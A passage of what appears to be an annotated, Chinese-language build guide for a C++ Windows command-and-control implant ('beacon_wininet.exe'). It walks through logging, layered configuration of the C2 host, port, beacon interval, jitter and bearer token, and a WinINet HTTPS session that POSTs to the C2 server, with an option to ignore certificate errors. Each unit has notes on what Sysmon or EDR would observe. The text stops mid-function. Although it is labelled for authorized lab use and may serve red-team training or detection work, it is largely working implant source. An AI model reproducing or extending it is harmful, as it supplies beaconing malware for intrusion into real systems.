            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char b[8];
                    std::snprintf(b, sizeof(b), "\\u%04x", static_cast<unsigned>(c));
                    out += b;
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    return out;
}

static std::string json_compact(const Json& j) {
    switch (j.type) {
        case Json::Type::Null: return "null";
        case Json::Type::Bool: return j.b ? "true" : "false";
        case Json::Type::Number: {
            if (j.is_int) return std::to_string(j.i);
            char buf[64];
            std::snprintf(buf, sizeof(buf), "%.17g", j.d);
            return std::string(buf);
        }
        case Json::Type::String: return "\"" + json_escape(j.s) + "\"";
        case Json::Type::Array: {
            std::string out = "[";
            for (size_t k = 0; k < j.a.size(); ++k) {
                if (k) out += ',';
                out += json_compact(j.a[k]);
            }
            out += ']';
            return out;
        }
        case Json::Type::Object: {
            std::string out = "{";
            for (size_t k = 0; k < j.o.size(); ++k) {
                if (k) out += ',';
                out += "\"" + json_escape(j.o[k].first) + "\":" + json_compact(j.o[k].second);
            }
            out += '}';
            return out;
        }
    }
    return "null";
}

// 把任意字节串清理为合法 UTF-8、单行、不超过 max_bytes 的文本；控制字符替换为空格，非法字节替换为 '?'。
// 用于日志 msg/err、证书主题与注册字段，避免日志/JSON 被注入换行或非法序列。
static std::string utf8_clean(const std::string& in, size_t max_bytes) {
    std::string out;
    out.reserve(std::min(in.size(), max_bytes));
    size_t i = 0;
    const size_t n = in.size();
    while (i < n) {
        unsigned char c = static_cast<unsigned char>(in[i]);
        size_t len = 0;
        unsigned cp = 0;
        bool ascii = false;
        if (c < 0x80) {
            if (c < 0x20 || c == 0x7F) {
                if (out.size() + 1 > max_bytes) break;
                out.push_back(' ');
                ++i;
                continue;
            }
            len = 1;
            cp = c;
            ascii = true;
        } else if ((c & 0xE0) == 0xC0) {
            len = 2;
            cp = c & 0x1F;
        } else if ((c & 0xF0) == 0xE0) {
            len = 3;
            cp = c & 0x0F;
        } else if ((c & 0xF8) == 0xF0) {
            len = 4;
            cp = c & 0x07;
        } else {
            if (out.size() + 1 > max_bytes) break;
            out.push_back('?');
            ++i;
            continue;
        }
        bool ok = true;
        if (!ascii) {
            ok = (i + len <= n);
            if (ok) {
                for (size_t k = 1; k < len; ++k) {
                    unsigned char cc = static_cast<unsigned char>(in[i + k]);
                    if ((cc & 0xC0) != 0x80) {
                        ok = false;
                        break;
                    }
                    cp = (cp << 6) | (cc & 0x3F);
                }
            }
            if (ok) {
                if ((len == 2 && cp < 0x80) || (len == 3 && cp < 0x800) || (len == 4 && cp < 0x10000) ||
                    cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) {
                    ok = false;
                }
            }
        }
        if (!ok) {
            if (out.size() + 1 > max_bytes) break;
            out.push_back('?');
            ++i;
            continue;
        }
        if (out.size() + len > max_bytes) break;
        out.append(in, i, len);
        i += len;
    }
    return out;
}

// 截断到 UTF-8 码点边界，供注册字段（hostname/username）使用。
static std::string utf8_truncate(const std::string& in, size_t max_bytes) {
    if (in.size() <= max_bytes) return in;
    size_t n = max_bytes;
    while (n > 0 && (static_cast<unsigned char>(in[n]) & 0xC0) == 0x80) --n;
    return in.substr(0, n);
}
```
条件：随同一单文件编译；`json_escape`/`json_compact` 与 `utf8_clean`/`utf8_truncate` 只在内存中处理字符串，不访问网络、文件或注册表。
检测/噪声：无独立系统行为；纯内存字符串处理，不产生文件、注册表、进程或网络事件。

续第 1 个单元：公共错误类型、时间函数与 D02 JSON Lines 日志输出（写 stderr）。
```cpp

// ============================================================================
// 2. 公共错误、时间、日志（D02 第 4 节 JSON Lines，写 stderr）
// ============================================================================

struct AppError {
    int rc = 2;               // D02 退出码分类 0–4
    std::string err;          // D02/D03 错误短码，如 E_NET
    std::string event;        // 日志 event
    std::string msg;          // 单行短句
    std::string detail;       // err 的简短原因
    std::string tid;          // 可选任务上下文
    bool transient = false;   // rc==2 时允许循环模式退避重试
};

[[noreturn]] static void throw_err(int rc, const std::string& err, const std::string& event,
                                   const std::string& msg, const std::string& detail = std::string()) {
    AppError e;
    e.rc = rc;
    e.err = err;
    e.event = event;
    e.msg = msg;
    e.detail = detail;
    e.transient = (rc == 2);
    throw e;
}

enum LogLevelValue { LOG_DEBUG = 0, LOG_INFO = 1, LOG_WARN = 2, LOG_ERROR = 3 };
static int g_log_level = LOG_INFO;

static int level_value(const std::string& s) {
    if (s == "DEBUG") return LOG_DEBUG;
    if (s == "INFO") return LOG_INFO;
    if (s == "WARN") return LOG_WARN;
    if (s == "ERROR") return LOG_ERROR;
    return -1;
}

static std::string rfc3339_now() {
    FILETIME ft;
    GetSystemTimePreciseAsFileTime(&ft); // UTC；毫秒由系统时间补齐
    SYSTEMTIME st;
    FileTimeToSystemTime(&ft, &st);
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  static_cast<unsigned>(st.wYear), static_cast<unsigned>(st.wMonth),
                  static_cast<unsigned>(st.wDay), static_cast<unsigned>(st.wHour),
                  static_cast<unsigned>(st.wMinute), static_cast<unsigned>(st.wSecond),
                  static_cast<unsigned>(st.wMilliseconds));
    return std::string(buf);
}

static unsigned long long now_unix_ms() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u;
    u.LowPart = ft.dwLowDateTime;
    u.HighPart = ft.dwHighDateTime;
    return (u.QuadPart - 116444736000000000ULL) / 10000ULL;
}

struct LogFields {
    const char* level = "INFO";
    std::string event;
    std::string session_id;
    std::string task_id;
    int rc = 0;
    std::string msg;
    std::string err;
    std::string remote_addr;
    bool has_bytes = false;
    size_t bytes = 0;
    bool has_duration = false;
    long long duration_ms = 0;
};

static LogFields make_log(const char* level, const char* event, std::string sid, std::string tid,
                          int rc, std::string msg) {
    LogFields f;
    f.level = level;
    f.event = event;
    f.session_id = std::move(sid);
    f.task_id = std::move(tid);
    f.rc = rc;
    f.msg = std::move(msg);
    return f;
}

// 单行 JSON 对象写 stderr；不打印令牌、Authorization、请求/响应体全文。
static void log_json(const LogFields& f) {
    int lv = level_value(f.level);
    if (lv < 0 || lv < g_log_level) return;
    std::string line;
    line.reserve(384);
    line += "{\"ts\":\"";
    line += rfc3339_now();
    line += "\",\"level\":\"";
    line += f.level;
    line += "\",\"component\":\"implant\",\"event\":\"";
    line += f.event;
    line += "\",\"session_id\":\"";
    line += f.session_id;
    line += "\",\"task_id\":\"";
    line += f.task_id;
    line += "\",\"rc\":";
    line += std::to_string(f.rc);
    line += ",\"msg\":\"";
    line += json_escape(utf8_clean(f.msg, 256));
    line += "\"";
    if (!f.err.empty()) {
        line += ",\"err\":\"";
        line += json_escape(utf8_clean(f.err, 256));
        line += "\"";
    }
    if (!f.remote_addr.empty()) {
        line += ",\"remote_addr\":\"";
        line += json_escape(f.remote_addr);
        line += "\"";
    }
    if (f.has_bytes) {
        line += ",\"bytes\":";
        line += std::to_string(f.bytes);
    }
    if (f.has_duration) {
        line += ",\"duration_ms\":";
        line += std::to_string(f.duration_ms);
    }
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}
```
条件：随同一单文件编译；只在当前进程内解析 JSON 与写 stderr，不发起网络访问、不写文件；JSON 解析拒绝 BOM、重复键、孤立代理项、非法 UTF-8 与超深嵌套。
检测/噪声：日志仅本地 stderr；若实验者把 stderr 重定向到文件，该文件可能含实验信息，按临时文件设置仅当前用户可读并在清理时删除；日志时间戳为 UTC 毫秒，可与 Sysmon/代理/服务端日志对时。

第 2 个单元解析命令行与配置文件，按 D02 优先级合并占位符、校验格式与范围，并限制 `<AUTH_TOKEN>` 只来自 `CSKF_AUTH_TOKEN` 或未入库 JSON。
```cpp
// ============================================================================
// 3. 配置：命令行 > CSKF_* 环境变量 > cskf.json > 编译期默认宏（D02 第 3 节）
// ============================================================================

struct CliOptions {
    bool help = false;
    bool once = false;
    bool has_config = false;
    std::string config_path;
    bool has_host = false;
    std::string host;
    bool has_port = false;
    std::string port;
    bool has_uri = false;
    std::string uri;
    bool has_ua = false;
    std::string ua;
    bool has_interval = false;
    std::string interval;
    bool has_jitter = false;
    std::string jitter;
    bool has_max_frame = false;
    std::string max_frame;
    bool has_insecure = false;
    bool insecure = false;
    bool has_log_level = false;
    std::string log_level;
};

struct Config {
    std::string host = CSKF_C2_HOST_DEFAULT;
    unsigned short port = static_cast<unsigned short>(CSKF_C2_PORT_DEFAULT);
    std::string uri = CSKF_URI_DEFAULT;
    std::string user_agent = CSKF_USER_AGENT_DEFAULT;
    std::string auth_token;
    unsigned int beacon_interval = static_cast<unsigned int>(CSKF_BEACON_INTERVAL_DEFAULT);
    int jitter = static_cast<int>(CSKF_JITTER_DEFAULT);
    unsigned int max_frame = static_cast<unsigned int>(CSKF_MAX_FRAME_DEFAULT);
    bool insecure = (CSKF_INSECURE_DEFAULT != 0);
    int log_level = LOG_INFO;
    bool once = false;
    std::string config_path;
};

static void print_usage(FILE* out) {
    std::fputs(
        "beacon_wininet.exe - WinINet HTTPS beacon/session wrapper (authorized lab only)\n"
        "Usage: beacon_wininet.exe [--once] [--config PATH] [--c2-host HOST] [--c2-port PORT]\n"
        "       [--uri PATH] [--user-agent UA] [--beacon-interval SEC] [--jitter PCT]\n"
        "       [--max-frame BYTES] [--insecure|--secure] [--log-level LEVEL] [--help]\n"
        "Priority: CLI > CSKF_* env > JSON file > compile-time defaults.\n"
        "AUTH_TOKEN: only CSKF_AUTH_TOKEN env or JSON auth_token (no CLI option, no default).\n"
        "Exit codes: 0 ok, 1 argument, 2 network/remote, 3 verify/parse, 4 permission/auth.\n",
        out);
}

[[noreturn]] static void cli_fail(const std::string& msg) {
    throw_err(1, "E_ARG", "config.fail", msg, "command line");
}

static bool parse_bool_text(const std::string& s, bool& out) {
    if (s == "true") {
        out = true;
        return true;
    }
    if (s == "false") {
        out = false;
        return true;
    }
    return false;
}

static void parse_cli(int argc, char** argv, CliOptions& c) {
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        std::string opt = arg;
        std::string inline_val;
        bool has_eq = false;
        if (arg.rfind("--", 0) == 0) {
            size_t eq = arg.find('=');
            if (eq != std::string::npos) {
                opt = arg.substr(0, eq);
                inline_val = arg.substr(eq + 1);
                has_eq = true;
            }
        }
        auto take_value = [&](std::string& out) {
            if (has_eq) {
                out = inline_val;
                return;
            }
            if (i + 1 >= argc) cli_fail(std::string("missing value for ") + opt);
            out = argv[++i];
        };
        if (opt == "--help") {
            if (has_eq) cli_fail("--help takes no value");
            c.help = true;
        } else if (opt == "--once") {
            if (has_eq) cli_fail("--once takes no value");
            c.once = true;
        } else if (opt == "--config") {
            take_value(c.config_path);
            c.has_config = true;
        } else if (opt == "--c2-host") {
            take_value(c.host);
            c.has_host = true;
        } else if (opt == "--c2-port") {
            take_value(c.port);
            c.has_port = true;
        } else if (opt == "--uri") {
            take_value(c.uri);
            c.has_uri = true;
        } else if (opt == "--user-agent") {
            take_value(c.ua);
            c.has_ua = true;
        } else if (opt == "--beacon-interval") {
            take_value(c.interval);
            c.has_interval = true;
        } else if (opt == "--jitter") {
            take_value(c.jitter);
            c.has_jitter = true;
        } else if (opt == "--max-frame") {
            take_value(c.max_frame);
            c.has_max_frame = true;
        } else if (opt == "--insecure") {
            c.has_insecure = true;
            if (has_eq) {
                if (!parse_bool_text(inline_val, c.insecure)) cli_fail("--insecure requires true or false");
            } else {
                c.insecure = true;
            }
        } else if (opt == "--secure") {
            if (has_eq) cli_fail("--secure takes no value");
            c.has_insecure = true;
            c.insecure = false;
        } else if (opt == "--log-level") {
            take_value(c.log_level);
            c.has_log_level = true;
        } else if (arg.rfind("--auth-token", 0) == 0) {
            // 令牌禁止出现在命令行（进程列表可见）；不把值写入日志或异常文本。
            cli_fail("--auth-token is not accepted; use CSKF_AUTH_TOKEN or JSON auth_token");
        } else if (opt.rfind("--", 0) == 0) {
            cli_fail(std::string("unknown option: ") + opt);
        } else {
            cli_fail("unexpected positional argument");
        }
    }
}
```
条件：随同一单文件编译；配置结构、用法与 `parse_cli` 只解析命令行参数并在内存中保存结果，不做网络访问、不写文件；非法参数抛 `E_ARG`。
检测/噪声：本子块无独立系统行为；命令行解析与校验为纯内存操作，不产生文件、注册表、进程或网络事件。

续第 2 个单元：严格整数/布尔解析、四层取值合并与格式/范围校验辅助。
```cpp

static bool parse_signed_strict(const std::string& s, long long& out) {
    if (s.empty() || s.size() > 20) return false;
    size_t start = 0;
    if (s[0] == '-') start = 1;
    if (start >= s.size()) return false;
    for (size_t i = start; i < s.size(); ++i) {
        if (s[i] < '0' || s[i] > '9') return false;
    }
    errno = 0;
    char* end = nullptr;
    long long v = std::strtoll(s.c_str(), &end, 10);
    if (errno == ERANGE || end != s.c_str() + s.size()) return false;
    out = v;
    return true;
}

static const char* env_nonempty(const char* name) {
    const char* v = std::getenv(name);
    if (!v || !*v) return nullptr;
    return v;
}

[[noreturn]] static void config_fail(int rc, const char* err, const std::string& msg,
                                     const std::string& detail = std::string()) {
    throw_err(rc, err, "config.fail", msg, detail);
}

static std::string pick_string(bool cli_set, const std::string& cli_val,
                               const char* env_name, const Json* root, const char* json_key,
                               const char* def_value) {
    if (cli_set) return cli_val;
    if (const char* e = env_nonempty(env_name)) return std::string(e);
    if (root) {
        if (const Json* v = root->find(json_key)) {
            if (v->type != Json::Type::String) {
                config_fail(3, "E_VERIFY", std::string("config field ") + json_key + " must be a string",
                            "json");
            }
            return v->s;
        }
    }
    return def_value ? std::string(def_value) : std::string();
}

static long long pick_int(bool cli_set, const std::string& cli_val,
                          const char* env_name, const Json* root, const char* json_key,
                          long long def_value, bool /*allow_negative*/) {
    // 数值统一按十进制有符号整数解析；负数与越界留给合并后的 require_range 按 E_ARG(1) 退出，
    // 语法错误按来源区分：命令行 1(E_ARG)，环境变量 3(E_VERIFY)。
    std::string opt = std::string("--") + json_key;
    for (char& ch : opt) {
        if (ch == '_') ch = '-';
    }
    if (cli_set) {
        long long v = 0;
        if (!parse_signed_strict(cli_val, v)) {
            config_fail(1, "E_ARG", "invalid integer for " + opt, "command line");
        }
        return v;
    }
    if (const char* e = env_nonempty(env_name)) {
        long long v = 0;
        if (!parse_signed_strict(e, v)) {
            config_fail(3, "E_VERIFY", std::string("environment variable ") + env_name +
                                            " is not a valid decimal integer", "env");
        }
        return v;
    }
    if (root) {
        if (const Json* j = root->find(json_key)) {
            if (j->type != Json::Type::Number || !j->is_int) {
                config_fail(3, "E_VERIFY", std::string("config field ") + json_key + " must be an integer",
                            "json");
            }
            return j->i;
        }
    }
    return def_value;
}

static bool pick_bool(bool cli_set, bool cli_val, const char* env_name,
                      const Json* root, const char* json_key, bool def_value) {
    if (cli_set) return cli_val;
    if (const char* e = env_nonempty(env_name)) {
        bool v = false;
        if (!parse_bool_text(e, v)) {
            config_fail(3, "E_VERIFY", std::string("environment variable ") + env_name +
                                            " must be true or false", "env");
        }
        return v;
    }
    if (root) {
        if (const Json* j = root->find(json_key)) {
            if (j->type != Json::Type::Bool) {
                config_fail(3, "E_VERIFY", std::string("config field ") + json_key + " must be boolean",
                            "json");
            }
            return j->b;
        }
    }
    return def_value;
}

static void require_range(long long v, long long lo, long long hi, const char* name) {
    if (v < lo || v > hi) {
        config_fail(1, "E_ARG", std::string("field ") + name + " is out of range");
    }
}

static bool valid_host(const std::string& s) {
    if (s.empty() || s.size() > 253) return false;
    for (unsigned char c : s) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '-';
        if (!ok) return false;
    }
    if (s.front() == '-' || s.front() == '.' || s.back() == '-' || s.back() == '.') return false;
    return true;
}

static bool valid_uri(const std::string& s) {
    if (s.empty() || s.size() > 256 || s[0] != '/') return false;
    if (s.size() > 1 && s.back() == '/') return false; // 端点以 s + "/register" 拼接，禁止尾部斜杠
    if (s.find("//") != std::string::npos) return false;
    for (unsigned char c : s) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '~' || c == '/' || c == '-';
        if (!ok) return false;
    }
    return true;
}

static bool valid_user_agent(const std::string& s) {
    if (s.empty() || s.size() > 256) return false;
    for (unsigned char c : s) {
        if (c < 0x20 || c > 0x7E) return false; // 禁止 CR/LF 与其他控制字符，避免请求头注入
    }
    return true;
}

static bool valid_token(const std::string& s) {
    if (s.size() < 16 || s.size() > 256) return false;
    for (unsigned char c : s) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '~' || c == '-';
        if (!ok) return false;
    }
    return true;
}

static bool load_config_object(const std::string& path, bool required, Json& root) {
    std::ifstream in(path, std::ios::binary);
    if (!in) {
        if (required) config_fail(1, "E_ARG", "config file cannot be opened", "path");
        return false; // 默认路径不存在时跳过文件层
    }
    std::string data;
    char buf[4096];
    while (in) {
        in.read(buf, static_cast<std::streamsize>(sizeof(buf)));
        std::streamsize n = in.gcount();
        if (n > 0) {
            data.append(buf, static_cast<size_t>(n));
            if (data.size() > 1048576) config_fail(3, "E_VERIFY", "config file exceeds 1 MiB", "config");
        }
    }
    if (in.bad()) config_fail(1, "E_ARG", "config file read error", "path");
    if (data.size() >= 3 && static_cast<unsigned char>(data[0]) == 0xEF &&
        static_cast<unsigned char>(data[1]) == 0xBB && static_cast<unsigned char>(data[2]) == 0xBF) {
        config_fail(3, "E_JSON", "config file must not contain a UTF-8 BOM");
    }
    try {
        JsonParser parser(data);
        root = parser.parse_document();
    } catch (const JsonError& e) {
        config_fail(3, "E_JSON", "config JSON is invalid", e.what);
    }
    if (root.type != Json::Type::Object) {
        config_fail(3, "E_JSON", "config top-level value must be an object");
    }
    return true;
}
```
条件：随同一单文件编译；`parse_signed_strict`、`env_nonempty`、`pick_*`、`valid_*` 与 `load_config_object` 只在内存中读取环境变量、校验字符串并读取配置 JSON；格式或范围不符由调用方归退出码 1，JSON 语法/编码错误归退出码 3。
检测/噪声：读取 `./cskf.json` 或 `--config` 指定路径会产生本地文件读取事件（可被 Sysmon 11/EDR 文件遥测观测）；不发起网络连接、不写文件或注册表。

续第 2 个单元：`load_config` 合并四层配置并完成运行参数校验。
```cpp

static void load_config(const CliOptions& cli, Config& cfg) {
    // 1) 配置路径：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT
    std::string path;
    bool explicit_path = false;
    if (cli.has_config) {
        path = cli.config_path;
        explicit_path = true;
        if (path.empty()) config_fail(1, "E_ARG", "config path must not be empty", "command line");
    } else if (const char* e = env_nonempty("CSKF_CONFIG")) {
        path = e;
        explicit_path = true;
    } else {
        path = CSKF_CONFIG_DEFAULT;
    }
    cfg.config_path = path;

    Json root;
    bool has_json = load_config_object(path, explicit_path, root);
    const Json* jroot = has_json ? &root : nullptr;

    // 2) 逐字段按 CLI > ENV > JSON > 默认宏 合并；随后统一校验格式与范围。
    cfg.host = pick_string(cli.has_host, cli.host, "CSKF_C2_HOST", jroot, "c2_host",
                           CSKF_C2_HOST_DEFAULT);
    if (!valid_host(cfg.host)) {
        config_fail(1, "E_ARG", "c2_host must be an IPv4 literal or DNS name of [A-Za-z0-9.-], 1-253 chars",
                    "host");
    }

    long long port = pick_int(cli.has_port, cli.port, "CSKF_C2_PORT", jroot, "c2_port",
                              CSKF_C2_PORT_DEFAULT, false);
    require_range(port, 1, 65535, "c2_port");
    cfg.port = static_cast<unsigned short>(port);

    cfg.uri = pick_string(cli.has_uri, cli.uri, "CSKF_URI", jroot, "uri", CSKF_URI_DEFAULT);
    if (!valid_uri(cfg.uri)) {
        config_fail(1, "E_ARG", "uri must start with '/', use [A-Za-z0-9._~/-] only, 1-256 chars, no '//' or trailing '/'",
                    "uri");
    }

    cfg.user_agent = pick_string(cli.has_ua, cli.ua, "CSKF_USER_AGENT", jroot, "user_agent",
                                 CSKF_USER_AGENT_DEFAULT);
    if (!valid_user_agent(cfg.user_agent)) {
        config_fail(1, "E_ARG", "user_agent must be printable ASCII (0x20-0x7E), 1-256 chars", "user_agent");
    }

    long long interval = pick_int(cli.has_interval, cli.interval, "CSKF_BEACON_INTERVAL", jroot,
                                  "beacon_interval", CSKF_BEACON_INTERVAL_DEFAULT, false);
    require_range(interval, 1, 86400, "beacon_interval");
    cfg.beacon_interval = static_cast<unsigned int>(interval);

    long long jitter = pick_int(cli.has_jitter, cli.jitter, "CSKF_JITTER", jroot, "jitter",
                                CSKF_JITTER_DEFAULT, true);
    require_range(jitter, 0, 90, "jitter");
    cfg.jitter = static_cast<int>(jitter);

    long long max_frame = pick_int(cli.has_max_frame, cli.max_frame, "CSKF_MAX_FRAME", jroot,
                                   "max_frame", CSKF_MAX_FRAME_DEFAULT, false);
    // 按 D02 第 3.2 节：数值越界按 E_ARG 退出 1（不采用 D03 的启动截断写法）。
    require_range(max_frame, 1024, 4194304, "max_frame");
    cfg.max_frame = static_cast<unsigned int>(max_frame);

    cfg.insecure = pick_bool(cli.has_insecure, cli.insecure, "CSKF_INSECURE", jroot, "insecure",
                             (CSKF_INSECURE_DEFAULT != 0));

    // 3) 令牌：只从环境变量或 JSON 读取；空串视为未设置；禁止编译默认与命令行。
    if (const char* e = env_nonempty("CSKF_AUTH_TOKEN")) {
        cfg.auth_token = e;
    } else if (jroot) {
        if (const Json* j = jroot->find("auth_token")) {
            if (j->type != Json::Type::String) {
                config_fail(3, "E_VERIFY", "config field auth_token must be a string", "json");
            }
            cfg.auth_token = j->s; // 空串视为未设置
        }
    }
    if (cfg.auth_token.empty()) {
        config_fail(1, "E_ARG", "auth_token is required (CSKF_AUTH_TOKEN or JSON auth_token)", "auth_token");
    }
    if (!valid_token(cfg.auth_token)) {
        config_fail(1, "E_ARG", "auth_token must be 16-256 chars of [A-Za-z0-9._~-]", "auth_token");
    }

    // 4) 日志级别：枚举校验
    std::string log_level = pick_string(cli.has_log_level, cli.log_level, "CSKF_LOG_LEVEL", jroot,
                                        "log_level", CSKF_LOG_LEVEL_DEFAULT);
    int lv = level_value(log_level);
    if (lv < 0) config_fail(1, "E_ARG", "log_level must be DEBUG, INFO, WARN or ERROR", "log_level");
    cfg.log_level = lv;
    g_log_level = lv;
    cfg.once = cli.once;

    // 5) 未知 JSON 字段：忽略，但只在 WARN 级别记一次数量（不打印字段名与值，避免泄露配置）。
    if (jroot) {
        static const char* kKnown[] = {"c2_host", "c2_port", "uri", "user_agent", "auth_token",
                                       "beacon_interval", "jitter", "max_frame", "insecure", "log_level"};
        size_t unknown = 0;
        for (const auto& kv : jroot->o) {
            bool known = false;
            for (const char* k : kKnown) {
                if (kv.first == k) {
                    known = true;
                    break;
                }
            }
            if (!known) ++unknown;
        }
        if (unknown > 0) {
            LogFields lf = make_log("WARN", "config.unknown", "", "", 0, "unknown config fields ignored");
            lf.has_bytes = true;
            lf.bytes = unknown;
            log_json(lf);
        }
    }
}
```
条件：仅读取 `--config`/`CSKF_CONFIG` 指定的 `cskf.json` 或当前进程环境变量；显式配置不存在、令牌缺失/非法、范围越界按退出码 1，JSON 语法/BOM/重复键/类型错误按退出码 3。
检测/噪声：配置读取本身不产生网络流量；`CSKF_AUTH_TOKEN` 可能被同机其他进程或审计记录看到，应在当前靶场会话临时设置并用后清理；含令牌的 JSON 不入库、不留快照；未知字段只记 `config.unknown` WARN 与数量。

第 3 个单元是 WinINet HTTPS 会话封装：按固定调用链创建根/连接/请求句柄，设置超时与缓存/重定向/无界面标志，按需在发送前设置安全标志，循环读取响应体并回收句柄。
```cpp
// ============================================================================
// 4. WinINet HTTPS 会话封装
//    InternetOpen -> InternetConnect(INTERNET_SERVICE_HTTP, INTERNET_FLAG_SECURE)
//    -> HttpOpenRequest -> HttpSendRequest -> HttpQueryInfo -> InternetQueryDataAvailable
//    -> InternetReadFile -> InternetCloseHandle
// ============================================================================

static const DWORD kConnectTimeoutMs = 10000; // 连接（含多地址累计）最长 10 s
static const DWORD kSendTimeoutMs = 10000;    // 请求头发送最长 10 s
static const DWORD kReceiveTimeoutMs = 15000; // 等待响应头/数据最长 15 s（文档：可能延后至多 6 s 才触发）
static const DWORD kConnectRetries = 2;       // 默认 5 次；靶场降到 2 次缩短失败等待

struct HttpResponse {
    DWORD status = 0;
    std::string body;
    unsigned long long duration_ms = 0;
    size_t bytes_out = 0;
    size_t bytes_in = 0;
    bool has_sec_flags = false;
    DWORD sec_flags = 0;
    std::string cert_subject;
    std::string cert_sha256_prefix; // 仅前 8 字节（16 hex），供日志对照，不保存完整证书
};

// 把 WinINet 的 GetLastError() 映射到 D02 的退出码分类与短码。
[[noreturn]] static void throw_wininet(const std::string& event, const std::string& stage, DWORD code) {
    int rc = 2;
    const char* short_code = "E_NET";
    switch (code) {
        case ERROR_INTERNET_SEC_CERT_DATE_INVALID:
        case ERROR_INTERNET_SEC_CERT_CN_INVALID:
        case ERROR_INTERNET_INVALID_CA:
        case ERROR_INTERNET_SEC_CERT_ERRORS:
        case ERROR_INTERNET_SEC_CERT_NO_REV:
        case ERROR_INTERNET_SEC_CERT_REV_FAILED:
        case ERROR_INTERNET_SEC_CERT_REVOKED:
        case ERROR_INTERNET_SEC_INVALID_CERT:
        case ERROR_INTERNET_SECURITY_CHANNEL_ERROR:
        case ERROR_INTERNET_FAILED_DUETOSECURITYCHECK:
        case ERROR_INTERNET_CLIENT_AUTH_CERT_NEEDED:
        case ERROR_INTERNET_CLIENT_AUTH_NOT_SETUP:
            rc = 3;
            short_code = "E_VERIFY";
            break;
        case ERROR_INTERNET_TIMEOUT:
            rc = 2;
            short_code = "E_TIMEOUT";
            break;
        case ERROR_INTERNET_INVALID_URL:
        case ERROR_INTERNET_UNRECOGNIZED_SCHEME:
            rc = 1;
            short_code = "E_ARG";
            break;
        default:
            rc = 2;
            short_code = "E_NET";
            break;
    }
    AppError e;
    e.rc = rc;
    e.err = short_code;
    e.event = event;
    e.msg = stage + " failed";
    e.detail = "wininet error " + std::to_string(static_cast<unsigned long>(code));
    e.transient = (rc == 2);
    throw e;
}

struct HandleGuard {
    HINTERNET h = nullptr;
    ~HandleGuard() {
        if (h) InternetCloseHandle(h);
    }
    HandleGuard() = default;
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
};
```
条件：随同一单文件编译；本子块只定义 WinINet 错误码映射、`HttpResponse` 结构与句柄 RAII 守卫，不主动建立连接或发起网络访问。
检测/噪声：本子块无独立系统行为；`HandleGuard` 仅在析构时调用 `InternetCloseHandle`，不产生文件、注册表或进程事件。

续第 3 个单元：`WinInetSession` 类负责 HTTPS 会话、请求发送、证书标志、响应读取与句柄回收。
```cpp

class WinInetSession {
public:
    explicit WinInetSession(const Config& cfg) : cfg_(cfg) {}
    ~WinInetSession() { close(); }

    void reset() { close(); }

    HttpResponse post(const std::string& endpoint, const std::string& body, const std::string& tag) {
        const std::string ev = tag + ".send";
        if (body.size() > cfg_.max_frame) {
            throw_err(3, "E_FRAME", tag + ".local", "request body exceeds max_frame",
                      "bytes=" + std::to_string(body.size()));
        }
        ensure(ev);
        const std::string path = cfg_.uri + endpoint;
        // 选择理由：SECURE 固定 TLS；RELOAD/NO_CACHE_WRITE/PRAGMA_NOCACHE 防止缓存回放旧任务或旧回执；
        // NO_UI 禁止证书/ Cookie 弹窗；NO_COOKIES 不读写共享 Cookie 库；NO_AUTO_REDIRECT 不跟随 3xx，
        // 避免把 Authorization 头带到其他主机。
        const DWORD flags = INTERNET_FLAG_SECURE | INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE |
                            INTERNET_FLAG_PRAGMA_NOCACHE | INTERNET_FLAG_NO_UI | INTERNET_FLAG_NO_COOKIES |
                            INTERNET_FLAG_NO_AUTO_REDIRECT;
        const char* accept_types[] = {"application/json", nullptr};
        HINTERNET hRequest = HttpOpenRequestA(hConnect_, "POST", path.c_str(), "HTTP/1.1", nullptr,
                                               accept_types, flags, 0);
        if (!hRequest) throw_wininet(ev, "HttpOpenRequest", GetLastError());
        HandleGuard guard;
        guard.h = hRequest;

        if (cfg_.insecure) {
            // 仅隔离靶场显式开启：在发送前改写请求句柄的安全标志。
            // 文档说明 INTERNET_OPTION_SECURITY_FLAGS 也可由 InternetQueryOption 读取已有位；
            // 读取失败时从 0 开始设置，仍覆盖未知 CA/吊销/日期/主机名/用途五类错误。
            DWORD sec = 0;
            DWORD sec_len = sizeof(sec);
            InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &sec, &sec_len);
            sec |= SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                   SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_REVOCATION |
                   SECURITY_FLAG_IGNORE_WRONG_USAGE;
            if (!InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &sec, sizeof(sec))) {
                throw_wininet("tls.option", "InternetSetOption(INTERNET_OPTION_SECURITY_FLAGS)",
                              GetLastError());
            }
        }

        // 追加头：HttpSendRequest 只接收 ASCII/ISO-8859-1 头；令牌已限定字符集且不写日志。
        std::string headers = "Content-Type: application/json;charset=utf-8\r\n"
                              "Accept: application/json\r\n"
                              "Authorization: Bearer " + cfg_.auth_token + "\r\n";
        LPVOID optional = body.empty() ? nullptr : const_cast<char*>(body.data());
        const DWORD optional_len = static_cast<DWORD>(body.size());
        const ULONGLONG t0 = GetTickCount64();
        BOOL sent = HttpSendRequestA(hRequest, headers.c_str(), static_cast<DWORD>(headers.size()),
                                     optional, optional_len);
        DWORD last = sent ? 0 : GetLastError();
